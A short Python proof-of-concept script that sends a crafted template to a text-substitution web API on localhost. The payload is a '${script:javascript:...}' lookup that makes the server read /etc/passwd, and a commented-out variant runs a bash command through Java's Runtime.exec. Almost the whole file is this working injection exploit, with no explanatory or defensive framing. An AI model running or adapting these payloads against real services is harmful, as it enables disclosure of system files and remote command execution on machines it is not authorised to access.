import json

from requests import post

if __name__ == '__main__':
    headers = {
        'Content-Type': 'application/json'
    }
    data = {
        "template": '${field}',
        "substitutions": {
            'field': '${script:javascript:java.nio.file.Files.readAllLines(java.nio.file.Path.of("/etc/passwd"))}'
            #'field': '${script:javascript:java.lang.Runtime.getRuntime().exec(["/bin/bash", "-c", "echo \'hey there\' > new.txt"])}'
        }
    }
    response = post(
        url="http://localhost:9877/api/text/substitute",
        headers=headers,
        data=json.dumps(data)
    )
    print(f'The response status code is {response.status_code}')
    msg = ''
    try:
        length = int(response.headers.get("Content-Length"))
        msg += f"Response length is {length}\n"
        if length > 0:
            msg += "response body:\n"
            msg += response.content.decode() + '\n'
        else:
            msg += "There is no response body\n"
    except TypeError:
        msg += "There is no response body\n"
    print(msg)